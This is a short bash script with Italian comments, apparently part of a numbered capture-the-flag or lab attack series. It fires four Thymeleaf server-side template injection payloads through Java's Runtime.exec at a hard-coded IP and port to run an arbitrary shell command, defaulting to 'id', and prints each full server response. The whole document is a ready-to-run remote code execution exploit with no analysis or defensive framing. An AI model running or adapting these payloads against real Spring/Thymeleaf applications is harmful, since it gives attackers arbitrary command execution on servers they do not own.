#!/bin/bash
# RCE via Thymeleaf SSTI - prova piu' varianti di payload e mostra la risposta COMPLETA
# Uso: ./10_ssti_rce.sh "comando"   (default: id)
TARGET="${TARGET:-http://154.57.164.82:30146}"
CMD="${1:-id}"

# varianti di payload Thymeleaf per eseguire CMD
declare -a payloads=(
  '__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("'"${CMD}"'").getInputStream()).next()}__::.x'
  '__${T(java.lang.Runtime).getRuntime().exec("'"${CMD}"'")}__::.x'
  '[[${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("'"${CMD}"'").getInputStream()).next()}]]'
  '(${T(java.lang.Runtime).getRuntime().exec("'"${CMD}"'")})'
)

i=0
for p in "${payloads[@]}"; do
  i=$((i+1))
  echo "==================== VARIANTE ${i} ===================="
  echo ">> payload: ${p}"
  resp=$(curl -sk -w '\n[HTTP %{http_code}]' "${TARGET}/" --data-urlencode "text=${p}")
  echo "---- risposta completa ----"
  echo "${resp}"
  echo
done
